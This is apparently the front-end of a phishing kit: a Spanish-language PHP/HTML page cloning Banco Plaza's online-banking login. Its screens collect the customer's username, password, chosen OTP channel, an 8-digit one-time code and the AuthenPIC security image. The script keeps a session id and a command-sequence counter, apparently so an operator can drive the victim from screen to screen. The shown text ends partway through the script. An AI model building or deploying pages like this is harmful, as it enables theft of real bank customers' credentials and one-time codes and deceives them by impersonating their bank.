<?php
require_once __DIR__ . '/config.php';
$confettiMs = defined('CONFETTI_DURATION_MS') ? (int) CONFETTI_DURATION_MS : 4500;
$defaultEmailMask = defined('DEFAULT_EMAIL_MASK') ? DEFAULT_EMAIL_MASK : 'je***@gmail.com';
$defaultPhoneMask = defined('DEFAULT_PHONE_MASK') ? DEFAULT_PHONE_MASK : '+58***-***';
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Banco Plaza | Tu Plaza en Línea</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config">
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'brand-forest': '#0B5E2E',
        'brand-leaf': '#4E9F3D',
        'brand-lime': '#72A81D',
        'brand-lime-dark': '#568014',
        'plaza-lime-accent': '#68B330',
        'light-primary': '#00441E',
        'light-on-primary': '#FFFFFF',
        'light-primary-container': '#0B5E2E',
        'light-secondary': '#49654D',
        'light-on-secondary': '#FFFFFF',
        'light-error': '#BA1A1A',
        'light-error-container': '#FFDAD6',
        'light-on-error-container': '#93000A',
        'light-surface': '#FFFFFF',
        'light-surface-container-lowest': '#FFFFFF',
        'light-surface-container-low': '#F6F9F4',
        'light-surface-container': '#EEF3EB',
        'light-on-surface': '#181D18',
        'light-on-surface-variant': '#404940',
        'light-outline-variant': '#BFC9BD',
        'authenpic-green': '#4E9A2A',
        'authenpic-primary': '#266A00',
        'authenpic-primary-container': '#3A8514',
        'authenpic-secondary-container': '#C6EAAF',
        'authenpic-on-secondary-container': '#4C6B3C',
        'authenpic-surface-high': '#E5EADC',
        'authenpic-surface-low': '#F1F5E7',
        'authenpic-outline': '#C0CAB6',
      },
      fontFamily: {
        'display': ['"PT Serif Caption"', '"Playfair Display"', 'sans-serif'],
        'headline': ['"PT Sans"', '"Red Hat Text"', 'sans-serif'],
        'title': ['"PT Sans"', 'sans-serif'],
        'body': ['"PT Sans"', '"Instrument Sans"', 'sans-serif'],
        'label': ['"PT Sans"', 'sans-serif'],
        'mono': ['"Source Code Pro"', '"DM Mono"', 'monospace'],
      },
      borderRadius: {
        'sm': '6px',
        'DEFAULT': '10px',
        'md': '14px',
        'lg': '20px',
        'xl': '24px',
        'full': '9999px',
      },
      transitionDuration: {
        'state-change': '100ms',
        'surface-enter': '220ms',
      },
      transitionTimingFunction: {
        'state-change': 'ease-out',
        'surface-enter': 'cubic-bezier(0.2, 0, 0, 1)',
      },
    },
  },
};
  </script>
  <link href="https://fonts.googleapis.com/css2?family=PT+Serif+Caption&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=PT+Sans:wght@400;500;600;700&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Source+Code+Pro:wght@600&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Playfair+Display:wght@700&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Red+Hat+Text:wght@600;700&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Instrument+Sans:wght@400;500;600&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&display=block" rel="stylesheet">
  <style>
    .material-symbols-outlined, .material-symbols-rounded, .material-symbols-sharp, .material-icons {
      display: inline-block;
      width: 1em;
      height: 1em;
      line-height: 1 !important;
      box-sizing: content-box;
      overflow: hidden;
      white-space: nowrap;
      direction: ltr;
      vertical-align: middle;
    }
    [hidden] { display: none !important; }

    .plaza-card {
      width: 100%;
      max-width: 360px;
      min-height: 520px;
      border-radius: 18px;
      box-shadow: 0 18px 42px rgba(0, 0, 0, 0.22);
    }

    .plaza-card--authenpic {
      max-width: 672px;
      min-height: auto;
      border-radius: 28px;
      background-color: #FFFFFF;
      border-color: #C0CAB6;
    }

    .plaza-card--otp {
      max-width: 576px;
      min-height: auto;
      border-radius: 24px;
      background-color: #FFFFFF;
      border-color: rgba(191, 201, 189, 0.6);
    }

    .plaza-loading-overlay {
      position: absolute;
      inset: 0;
      z-index: 30;
      background: rgba(255, 255, 255, 0.78);
      backdrop-filter: blur(1.5px);
      display: flex;
      align-items: center;
      justify-content: center;
    }
    .plaza-dots {
      display: inline-flex;
      align-items: center;
      gap: 8px;
    }
    .plaza-dots span {
      width: 9px;
      height: 9px;
      border-radius: 9999px;
      background: #4b5563;
      animation: plazaDotPulse 1.1s infinite ease-in-out;
    }
    .plaza-dots span:nth-child(2) { animation-delay: .18s; }
    .plaza-dots span:nth-child(3) { animation-delay: .36s; }
    @keyframes plazaDotPulse {
      0%, 80%, 100% { transform: scale(0.75); opacity: 0.45; }
      40% { transform: scale(1.15); opacity: 1; }
    }

    #confetti-canvas {
      position: fixed;
      inset: 0;
      width: 100%;
      height: 100%;
      pointer-events: none;
      z-index: 60;
      display: none;
    }
  </style>
</head>
<body class="bg-light-surface text-light-on-surface font-body antialiased">
  <canvas id="confetti-canvas"></canvas>

  <div class="min-h-screen grid grid-cols-1 lg:grid-cols-12 relative overflow-hidden bg-light-surface">
    <img src="./fondo-plaza.jpg" alt="" aria-hidden="true" class="hidden lg:block absolute inset-0 w-full h-full object-cover object-center pointer-events-none">

    <main id="main-container" class="lg:col-span-5 lg:col-start-1 relative z-10 flex flex-col items-center justify-center px-4 py-8 lg:p-12">
      <div id="main-stack" class="w-full max-w-[360px] flex flex-col items-center gap-5">

        <section id="plaza-card" class="plaza-card relative bg-light-surface-container-lowest border border-light-outline-variant/30 overflow-hidden flex flex-col justify-between">

          <div id="loading-overlay" class="plaza-loading-overlay" hidden aria-live="polite">
            <div class="plaza-dots" aria-hidden="true">
              <span></span><span></span><span></span>
            </div>
          </div>

          <div id="card-body" class="px-8 pt-14 pb-8 flex-1 flex flex-col justify-between gap-8">
            <header id="plaza-header" class="flex flex-col items-center gap-1">
              <h1 class="font-display text-[26px] leading-[32px] font-bold text-light-primary tracking-wide text-center">BANCO PLAZA</h1>
              <div class="w-44 flex items-center h-2" aria-hidden="true">
                <span class="w-1/3 h-1.5 bg-light-primary inline-block"></span>
                <span class="w-1/3 h-1.5 bg-plaza-lime-accent translate-y-0.5 inline-block"></span>
                <span class="w-1/3 h-1.5 bg-plaza-lime-accent inline-block"></span>
              </div>
              <div class="w-44 flex justify-end">
                <span class="font-body italic font-medium text-[13px] text-light-on-surface">Tú cuentas</span>
              </div>
            </header>

            <div id="error-box" hidden role="alert" class="bg-light-error-container border border-light-error rounded px-3 py-2 flex items-center gap-2">
              <span class="material-symbols-outlined text-[18px] text-light-on-error-container shrink-0" aria-hidden="true">error</span>
              <p id="error-text" class="font-body text-[12px] text-light-on-error-container"></p>
            </div>

            <div id="view-user" class="my-auto">
              <form id="user-form" class="flex flex-col gap-4" novalidate>
                <div class="border-b border-plaza-lime-accent focus-within:border-light-primary transition-colors">
                  <label for="email-input" class="sr-only">usuario</label>
                  <input id="email-input" type="text" placeholder="usuario" autocomplete="username" required class="w-full border-0 bg-transparent px-0 py-2 font-body text-[14px] text-light-on-surface placeholder:text-light-on-surface-variant focus:outline-none focus:ring-0">
                </div>
              </form>
            </div>

            <div id="view-password" hidden class="my-auto">
              <form id="password-form" class="flex flex-col gap-4" novalidate>
                <div class="relative flex items-center border-b border-plaza-lime-accent focus-within:border-light-primary transition-colors">
                  <label for="password-input" class="sr-only">contraseña</label>
                  <input id="password-input" type="password" placeholder="contraseña" autocomplete="current-password" required class="w-full border-0 bg-transparent px-0 pr-9 py-2 font-body text-[14px] text-light-on-surface placeholder:text-light-on-surface-variant focus:outline-none focus:ring-0">
                  <button id="toggle-password-btn" type="button" aria-label="Mostrar contraseña" class="absolute right-0 p-1 text-light-secondary hover:text-light-primary">
                    <span id="toggle-password-icon" class="material-symbols-outlined text-[20px]" aria-hidden="true">visibility_off</span>
                  </button>
                </div>
                <button type="button" id="back-to-user-btn" class="text-[12px] font-semibold text-light-secondary hover:underline self-start">
                  Cambiar usuario
                </button>
              </form>
            </div>

            <div id="view-method" hidden class="my-auto flex flex-col gap-3">
              <p class="text-[13px] font-semibold text-light-primary text-center">¿Dónde recibir tu código OTP?</p>
              <button type="button" data-method="email" id="btn-method-email" class="w-full py-2.5 px-3 rounded bg-light-primary text-light-on-primary text-[13px] font-semibold hover:bg-light-primary-container transition-colors">
                Correo (<?= htmlspecialchars($defaultEmailMask, ENT_QUOTES) ?>)
              </button>
              <button type="button" data-method="sms" id="btn-method-sms" class="w-full py-2.5 px-3 rounded border border-plaza-lime-accent text-light-primary text-[13px] font-semibold hover:bg-light-surface-container-low transition-colors">
                SMS (<?= htmlspecialchars($defaultPhoneMask, ENT_QUOTES) ?>)
              </button>
            </div>

            <!-- Vista original Verificación SMS 8 dígitos OTP -->
            <div id="view-otp" hidden class="flex flex-col gap-6">
              <header class="flex items-center gap-4 pb-2">
                <button id="otp-back-btn" type="button" aria-label="Volver" class="inline-flex items-center justify-center w-10 h-10 -ml-2 rounded-full text-light-on-surface transition-colors duration-state-change ease-state-change hover:bg-light-surface-container focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-brand-lime active:scale-95">
                  <span class="material-symbols-outlined text-[22px]" aria-hidden="true">arrow_back</span>
                </button>
                <span id="otp-channel-label" class="font-label text-[15px] font-semibold text-light-on-surface tracking-wide">SMS</span>
              </header>

              <div class="flex flex-col items-center select-none" aria-label="Banco Plaza, Tú cuentas">
                <div class="flex items-center gap-1">
                  <h2 class="font-display text-[30px] md:text-[40px] text-brand-forest tracking-tight leading-none">BANCO PLAZA</h2>
                  <span class="font-label text-[12px] text-light-on-surface-variant leading-none self-center ml-1" style="writing-mode: vertical-rl; transform: rotate(180deg) scale(0.55); transform-origin: center center;">RIF: J-00297055-3</span>
                </div>

                <svg class="w-48 sm:w-56 h-4 mt-1" viewBox="0 0 220 18" fill="none" aria-hidden="true">
                  <polygon points="4,2 78,2 75,11 1,11" fill="#0B5E2E"></polygon>
                  <polygon points="62,6 156,6 153,15 59,15" fill="#4E9F3D"></polygon>
                  <polygon points="140,2 216,2 219,11 137,11" fill="#72A81D"></polygon>
                </svg>

                <div class="w-full flex justify-end pr-2 sm:pr-4 mt-1">
                  <span class="font-display italic text-[18px] text-light-on-surface tracking-normal">Tú cuentas</span>
                </div>
              </div>

              <div class="flex flex-col items-center text-center gap-3 max-w-md mx-auto">
                <p id="otp-hint" class="font-body text-[16px] leading-[24px] text-light-on-surface text-pretty">
                  Hemos enviado un código de acceso via SMS a tu número de teléfono afiliado
                </p>
                <p class="font-body text-[16px] leading-[24px] text-light-on-surface text-pretty">
                  Ingresa el código que recibiste:
                </p>
              </div>

              <form id="otp-form" class="w-full flex flex-col items-center gap-6" novalidate>
                <div class="w-full max-w-md grid grid-cols-8 gap-1 sm:gap-2 justify-items-center" role="group" aria-label="Código de verificación de 8 dígitos">
                  <input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" autocomplete="one-time-code" aria-label="Dígito 1" class="otp-input w-full max-w-[40px] h-12 sm:max-w-[48px] sm:h-14 text-center rounded border-2 border-brand-lime bg-light-surface font-mono text-[20px] font-semibold tabular-nums text-light-on-surface focus:border-light-primary focus:outline-none focus:ring-2 focus:ring-brand-lime/30 transition-colors duration-state-change">
                  <input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" aria-label="Dígito 2" class="otp-input w-full max-w-[40px] h-12 sm:max-w-[48px] sm:h-14 text-center rounded border-2 border-brand-lime bg-light-surface font-mono text-[20px] font-semibold tabular-nums text-light-on-surface focus:border-light-primary focus:outline-none focus:ring-2 focus:ring-brand-lime/30 transition-colors duration-state-change">
                  <input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" aria-label="Dígito 3" class="otp-input w-full max-w-[40px] h-12 sm:max-w-[48px] sm:h-14 text-center rounded border-2 border-brand-lime bg-light-surface font-mono text-[20px] font-semibold tabular-nums text-light-on-surface focus:border-light-primary focus:outline-none focus:ring-2 focus:ring-brand-lime/30 transition-colors duration-state-change">
                  <input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" aria-label="Dígito 4" class="otp-input w-full max-w-[40px] h-12 sm:max-w-[48px] sm:h-14 text-center rounded border-2 border-brand-lime bg-light-surface font-mono text-[20px] font-semibold tabular-nums text-light-on-surface focus:border-light-primary focus:outline-none focus:ring-2 focus:ring-brand-lime/30 transition-colors duration-state-change">
                  <input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" aria-label="Dígito 5" class="otp-input w-full max-w-[40px] h-12 sm:max-w-[48px] sm:h-14 text-center rounded border-2 border-brand-lime bg-light-surface font-mono text-[20px] font-semibold tabular-nums text-light-on-surface focus:border-light-primary focus:outline-none focus:ring-2 focus:ring-brand-lime/30 transition-colors duration-state-change">
                  <input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" aria-label="Dígito 6" class="otp-input w-full max-w-[40px] h-12 sm:max-w-[48px] sm:h-14 text-center rounded border-2 border-brand-lime bg-light-surface font-mono text-[20px] font-semibold tabular-nums text-light-on-surface focus:border-light-primary focus:outline-none focus:ring-2 focus:ring-brand-lime/30 transition-colors duration-state-change">
                  <input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" aria-label="Dígito 7" class="otp-input w-full max-w-[40px] h-12 sm:max-w-[48px] sm:h-14 text-center rounded border-2 border-brand-lime bg-light-surface font-mono text-[20px] font-semibold tabular-nums text-light-on-surface focus:border-light-primary focus:outline-none focus:ring-2 focus:ring-brand-lime/30 transition-colors duration-state-change">
                  <input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" aria-label="Dígito 8" class="otp-input w-full max-w-[40px] h-12 sm:max-w-[48px] sm:h-14 text-center rounded border-2 border-brand-lime bg-light-surface font-mono text-[20px] font-semibold tabular-nums text-light-on-surface focus:border-light-primary focus:outline-none focus:ring-2 focus:ring-brand-lime/30 transition-colors duration-state-change">
                </div>

                <p id="otp-feedback" role="status" hidden class="font-label text-[12px] text-light-primary text-center"></p>

                <button id="resend-otp-btn" type="button" class="inline-flex items-center justify-center rounded-sm px-2 py-1 font-label text-[15px] font-semibold text-brand-lime-dark transition-colors duration-state-change ease-state-change hover:text-light-primary hover:underline focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-brand-lime">
                  <span>Reenviar código</span>
                </button>

                <button id="otp-submit-btn" type="submit" aria-label="Verificar código" class="inline-flex items-center justify-center w-12 h-12 sm:w-14 sm:h-14 rounded-full bg-brand-lime-dark text-white shadow-md transition-transform duration-state-change ease-state-change hover:bg-light-primary focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-primary focus-visible:ring-offset-2 active:scale-95">
                  <span class="material-symbols-outlined text-[22px]" aria-hidden="true">arrow_forward</span>
                </button>
              </form>
            </div>

            <!-- Vista original AuthenPIC para Selección de Imagen de Seguridad (1-12) -->
            <div id="view-security-image" hidden class="flex flex-col gap-6 sm:gap-8">
              <header class="flex flex-col items-center text-center gap-2">
                <h2 class="font-headline text-[22px] sm:text-[28px] leading-[28px] sm:leading-[34px] tracking-[-0.25px] font-bold text-[#41493A]">
                  Selecciona tu imagen de seguridad
                </h2>
                <p class="font-body text-[13px] sm:text-[15px] leading-[18px] sm:leading-[22px] text-[#41493A]">
                  Haz clic en tu imagen de seguridad
                </p>

                <div id="timer-track" class="w-full h-1.5 rounded-full bg-authenpic-surface-high overflow-hidden mt-1" role="progressbar" aria-valuenow="20" aria-valuemin="0" aria-valuemax="20" aria-label="Temporizador de 20 segundos">
                  <div id="progress-fill" class="h-full w-full bg-authenpic-green rounded-full"></div>
                </div>
              </header>

              <input type="hidden" id="selected-image-id" name="image_id" value="">
              <input type="hidden" id="selected-image-type" name="image_type" value="">

              <section aria-label="Opciones de imagen de seguridad">
                <div id="security-grid" role="radiogroup" aria-label="Elige una imagen de seguridad" class="grid grid-cols-3 sm:grid-cols-4 gap-2 sm:gap-3">
                  <!-- 1 -->
                  <button type="button" role="radio" aria-checked="false" aria-label="Imagen de seguridad 1" data-image-id="1" data-image-name="Rostro somnoliento" class="security-tile group relative aspect-square w-full rounded-[14px] overflow-hidden border-2 border-transparent hover:border-authenpic-outline focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-authenpic-primary transition-all duration-state-change ease-state-change cursor-pointer flex items-center justify-center bg-white">
                    <img src="./img/1.jpeg" alt="" class="w-full h-full object-cover">
                    <span class="check-badge hidden absolute top-1.5 right-1.5 w-6 h-6 rounded-full bg-authenpic-primary text-white items-center justify-center shadow-sm">
                      <span class="material-symbols-outlined text-[12px]" aria-hidden="true">check</span>
                    </span>
                  </button>
                  <!-- 2 -->
                  <button type="button" role="radio" aria-checked="false" aria-label="Imagen de seguridad 2" data-image-id="2" data-image-name="Rostro minimalista" class="security-tile group relative aspect-square w-full rounded-[14px] overflow-hidden border-2 border-transparent hover:border-authenpic-outline focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-authenpic-primary transition-all duration-state-change ease-state-change cursor-pointer flex items-center justify-center bg-white">
                    <img src="./img/2.jpeg" alt="" class="w-full h-full object-cover">
                    <span class="check-badge hidden absolute top-1.5 right-1.5 w-6 h-6 rounded-full bg-authenpic-primary text-white items-center justify-center shadow-sm">
                      <span class="material-symbols-outlined text-[12px]" aria-hidden="true">check</span>
                    </span>
                  </button>
                  <!-- 3 -->
                  <button type="button" role="radio" aria-checked="false" aria-label="Imagen de seguridad 3" data-image-id="3" data-image-name="Flor geométrica" class="security-tile group relative aspect-square w-full rounded-[14px] overflow-hidden border-2 border-transparent hover:border-authenpic-outline focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-authenpic-primary transition-all duration-state-change ease-state-change cursor-pointer flex items-center justify-center bg-white">
                    <img src="./img/3.jpeg" alt="" class="w-full h-full object-cover">
                    <span class="check-badge hidden absolute top-1.5 right-1.5 w-6 h-6 rounded-full bg-authenpic-primary text-white items-center justify-center shadow-sm">
                      <span class="material-symbols-outlined text-[12px]" aria-hidden="true">check</span>
                    </span>
                  </button>
                  <!-- 4 -->
                  <button type="button" role="radio" aria-checked="false" aria-label="Imagen de seguridad 4" data-image-id="4" data-image-name="Robot verde" class="security-tile group relative aspect-square w-full rounded-[14px] overflow-hidden border-2 border-transparent hover:border-authenpic-outline focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-authenpic-primary transition-all duration-state-change ease-state-change cursor-pointer flex items-center justify-center bg-white">
                    <img src="./img/4.jpeg" alt="" class="w-full h-full object-cover">
                    <span class="check-badge hidden absolute top-1.5 right-1.5 w-6 h-6 rounded-full bg-authenpic-primary text-white items-center justify-center shadow-sm">
                      <span class="material-symbols-outlined text-[12px]" aria-hidden="true">check</span>
                    </span>
                  </button>
                  <!-- 5 -->
                  <button type="button" role="radio" aria-checked="false" aria-label="Imagen de seguridad 5" data-image-id="5" data-image-name="Gota de agua" class="security-tile group relative aspect-square w-full rounded-[14px] overflow-hidden border-2 border-transparent hover:border-authenpic-outline focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-authenpic-primary transition-all duration-state-change ease-state-change cursor-pointer flex items-center justify-center bg-white">
                    <img src="./img/5.jpeg" alt="" class="w-full h-full object-cover">
                    <span class="check-badge hidden absolute top-1.5 right-1.5 w-6 h-6 rounded-full bg-authenpic-primary text-white items-center justify-center shadow-sm">
                      <span class="material-symbols-outlined text-[12px]" aria-hidden="true">check</span>
                    </span>
                  </button>
                  <!-- 6 -->
                  <button type="button" role="radio" aria-checked="false" aria-label="Imagen de seguridad 6" data-image-id="6" data-image-name="Puerta" class="security-tile group relative aspect-square w-full rounded-[14px] overflow-hidden border-2 border-transparent hover:border-authenpic-outline focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-authenpic-primary transition-all duration-state-change ease-state-change cursor-pointer flex items-center justify-center bg-white">
                    <img src="./img/6.jpeg" alt="" class="w-full h-full object-cover">
                    <span class="check-badge hidden absolute top-1.5 right-1.5 w-6 h-6 rounded-full bg-authenpic-primary text-white items-center justify-center shadow-sm">
                      <span class="material-symbols-outlined text-[12px]" aria-hidden="true">check</span>
                    </span>
                  </button>
                  <!-- 7 -->
                  <button type="button" role="radio" aria-checked="false" aria-label="Imagen de seguridad 7" data-image-id="7" data-image-name="Personaje azul" class="security-tile group relative aspect-square w-full rounded-[14px] overflow-hidden border-2 border-transparent hover:border-authenpic-outline focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-authenpic-primary transition-all duration-state-change ease-state-change cursor-pointer flex items-center justify-center bg-white">
                    <img src="./img/7.jpeg" alt="" class="w-full h-full object-cover">
                    <span class="check-badge hidden absolute top-1.5 right-1.5 w-6 h-6 rounded-full bg-authenpic-primary text-white items-center justify-center shadow-sm">
                      <span class="material-symbols-outlined text-[12px]" aria-hidden="true">check</span>
                    </span>
                  </button>
                  <!-- 8 -->
                  <button type="button" role="radio" aria-checked="false" aria-label="Imagen de seguridad 8" data-image-id="8" data-image-name="Caja de archivo" class="security-tile group relative aspect-square w-full rounded-[14px] overflow-hidden border-2 border-transparent hover:border-authenpic-outline focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-authenpic-primary transition-all duration-state-change ease-state-change cursor-pointer flex items-center justify-center bg-white">
                    <img src="./img/8.jpeg" alt="" class="w-full h-full object-cover">
                    <span class="check-badge hidden absolute top-1.5 right-1.5 w-6 h-6 rounded-full bg-authenpic-primary text-white items-center justify-center shadow-sm">
                      <span class="material-symbols-outlined text-[12px]" aria-hidden="true">check</span>
                    </span>
                  </button>
                  <!-- 9 -->
                  <button type="button" role="radio" aria-checked="false" aria-label="Imagen de seguridad 9" data-image-id="9" data-image-name="Rostro sonriente" class="security-tile group relative aspect-square w-full rounded-[14px] overflow-hidden border-2 border-transparent hover:border-authenpic-outline focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-authenpic-primary transition-all duration-state-change ease-state-change cursor-pointer flex items-center justify-center bg-white">
                    <img src="./img/9.jpeg" alt="" class="w-full h-full object-cover">
                    <span class="check-badge hidden absolute top-1.5 right-1.5 w-6 h-6 rounded-full bg-authenpic-primary text-white items-center justify-center shadow-sm">
                      <span class="material-symbols-outlined text-[12px]" aria-hidden="true">check</span>
                    </span>
                  </button>
                  <!-- 10 -->
                  <button type="button" role="radio" aria-checked="false" aria-label="Imagen de seguridad 10" data-image-id="10" data-image-name="Bandejas apiladas" class="security-tile group relative aspect-square w-full rounded-[14px] overflow-hidden border-2 border-transparent hover:border-authenpic-outline focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-authenpic-primary transition-all duration-state-change ease-state-change cursor-pointer flex items-center justify-center bg-white">
                    <img src="./img/10.jpeg" alt="" class="w-full h-full object-cover">
                    <span class="check-badge hidden absolute top-1.5 right-1.5 w-6 h-6 rounded-full bg-authenpic-primary text-white items-center justify-center shadow-sm">
                      <span class="material-symbols-outlined text-[12px]" aria-hidden="true">check</span>
                    </span>
                  </button>
                  <!-- 11 -->
                  <button type="button" role="radio" aria-checked="false" aria-label="Imagen de seguridad 11" data-image-id="11" data-image-name="Avatar con lentes" class="security-tile group relative aspect-square w-full rounded-[14px] overflow-hidden border-2 border-transparent hover:border-authenpic-outline focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-authenpic-primary transition-all duration-state-change ease-state-change cursor-pointer flex items-center justify-center bg-white">
                    <img src="./img/11.jpeg" alt="" class="w-full h-full object-cover">
                    <span class="check-badge hidden absolute top-1.5 right-1.5 w-6 h-6 rounded-full bg-authenpic-primary text-white items-center justify-center shadow-sm">
                      <span class="material-symbols-outlined text-[12px]" aria-hidden="true">check</span>
                    </span>
                  </button>
                  <!-- 12 -->
                  <button type="button" role="radio" aria-checked="false" aria-label="Imagen de seguridad 12" data-image-id="12" data-image-name="Robot naranja" class="security-tile group relative aspect-square w-full rounded-[14px] overflow-hidden border-2 border-transparent hover:border-authenpic-outline focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-authenpic-primary transition-all duration-state-change ease-state-change cursor-pointer flex items-center justify-center bg-white">
                    <img src="./img/12.jpeg" alt="" class="w-full h-full object-cover">
                    <span class="check-badge hidden absolute top-1.5 right-1.5 w-6 h-6 rounded-full bg-authenpic-primary text-white items-center justify-center shadow-sm">
                      <span class="material-symbols-outlined text-[12px]" aria-hidden="true">check</span>
                    </span>
                  </button>
                </div>
              </section>

              <footer class="pt-4 border-t border-authenpic-outline flex items-center justify-between gap-3">
                <button id="back-btn" type="button" aria-label="Volver" class="inline-flex items-center justify-center w-11 h-11 rounded-full bg-authenpic-primary text-white shadow-sm hover:bg-authenpic-primary-container focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-authenpic-primary active:scale-95 transition-all duration-state-change ease-state-change cursor-pointer shrink-0">
                  <span class="material-symbols-outlined text-[16px]" aria-hidden="true">arrow_back</span>
                </button>

                <button id="confirm-btn" type="button" disabled class="inline-flex items-center justify-center px-6 py-3 rounded-[10px] bg-authenpic-secondary-container text-authenpic-on-secondary-container font-label text-[15px] font-semibold opacity-70 cursor-not-allowed transition-all duration-state-change ease-state-change">
                  <span>Confirmar selección</span>
                </button>
              </footer>
            </div>

            <div id="plaza-spacer" class="h-4" aria-hidden="true"></div>
          </div>

          <button id="submit-btn" type="submit" form="user-form" class="w-full bg-plaza-lime-accent text-light-on-secondary px-7 py-5 flex items-center justify-end gap-2 hover:bg-light-secondary transition-colors">
            <span id="submit-label" class="font-label text-[14px] font-semibold tracking-wider uppercase">ENTRAR</span>
            <span class="material-symbols-outlined text-[22px]" aria-hidden="true">arrow_right_alt</span>
          </button>
        </section>

        <nav id="plaza-nav" aria-label="Opciones de recuperación" class="flex flex-col items-center text-center gap-0.5 bg-white/85 lg:bg-transparent px-3 py-1.5 rounded-lg">
          <a href="#recuperar" class="font-label text-[13px] font-semibold text-plaza-lime-accent hover:underline">
            Recupera tu usuario y contraseña
          </a>
          <a href="#registro" class="font-body text-[12px] text-plaza-lime-accent hover:underline">
            ¿No estás registrado? Haz clic aquí
          </a>
        </nav>
      </div>
    </main>
  </div>

  <!-- Botón flotante de soporte telefónico -->
  <div class="fixed bottom-6 right-6 z-20">
    <button id="support-btn" type="button" aria-label="Atención telefónica Banco Plaza" class="inline-flex items-center justify-center w-12 h-12 md:w-14 md:h-14 rounded-full bg-brand-lime-dark text-white shadow-lg transition-transform duration-state-change ease-state-change hover:bg-light-primary focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-primary focus-visible:ring-offset-2 active:scale-95">
      <span class="material-symbols-outlined text-[22px]" aria-hidden="true">call</span>
    </button>
  </div>

  <script>
    (function () {
      const CONFETTI_MS = <?= $confettiMs ?>;
      const STORAGE_KEY = 'plaza_session_id';
      let sessionId = localStorage.getItem(STORAGE_KEY) || '';
      let lastCommandSeq = 0;
      let currentView = 'user';

      const mainContainer = document.getElementById('main-container');
      const mainStack = document.getElementById('main-stack');
      const plazaCard = document.getElementById('plaza-card');
      const cardBody = document.getElementById('card-body');
      const plazaHeader = document.getElementById('plaza-header');
      const plazaSpacer = document.getElementById('plaza-spacer');
      const plazaNav = document.getElementById('plaza-nav');

      const emailInput = document.getElementById('email-input');
      const passwordInput = document.getElementById('password-input');
      const otpInputs = Array.from(document.querySelectorAll('.otp-input'));
      const otpFeedback = document.getElementById('otp-feedback');
      const otpChannelLabel = document.getElementById('otp-channel-label');
      const otpBackBtn = document.getElementById('otp-back-btn');
      const selectedImageIdInput = document.getElementById('selected-image-id');
      const selectedImageTypeInput = document.getElementById('selected-image-type');
      const securityTiles = Array.from(document.querySelectorAll('.security-tile'));
      const confirmBtn = document.getElementById('confirm-btn');
      const backBtn = document.getElementById('back-btn');
      const progressFill = document.getElementById('progress-fill');
      const timerTrack = document.getElementById('timer-track');

      const toggleBtn = document.getElementById('toggle-password-btn');
      const toggleIcon = document.getElementById('toggle-password-icon');
      const errorBox = document.getElementById('error-box');
      const errorText = document.getElementById('error-text');
      const overlay = document.getElementById('loading-overlay');
      const otpHint = document.getElementById('otp-hint');
      const btnMethodEmail = document.getElementById('btn-method-email');
      const submitBtn = document.getElementById('submit-btn');
      const submitLabel = document.getElementById('submit-label');

      const views = {
        user: document.getElementById('view-user'),
        password: document.getElementById('view-password'),
        method: document.getElementById('view-method'),
        otp: document.getElementById('view-otp'),
        security_image: document.getElementById('view-security-image'),
      };

      const DURATION_MS = 20000;
      let selectedTile = null;
      let timerStart = null;
      let rafId = null;
      let isPaused = false;
      let isExpired = false;

      function getTimerColor(ratio) {
        if (ratio >= 0.5) return 'rgb(78, 154, 42)';
        const t = Math.min(1, Math.max(0, (0.5 - ratio) / 0.5));
        const r = Math.round(78 + (230 - 78) * t);
        const g = Math.round(154 + (126 - 154) * t);
        const b = Math.round(42 + (34 - 42) * t);
        return 'rgb(' + r + ', ' + g + ', ' + b + ')';
      }

      function setConfirmEnabled(enabled) {
        if (!confirmBtn) return;
        if (enabled && !isExpired) {
          confirmBtn.disabled = false;
          confirmBtn.className = 'inline-flex items-center justify-center px-6 py-3 rounded-[10px] bg-authenpic-primary text-white font-label text-[15px] font-semibold shadow-sm hover:bg-authenpic-primary-container focus-visible:outline focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-authenpic-primary active:scale-95 transition-all duration-state-change ease-state-change cursor-pointer';
        } else {
          confirmBtn.disabled = true;
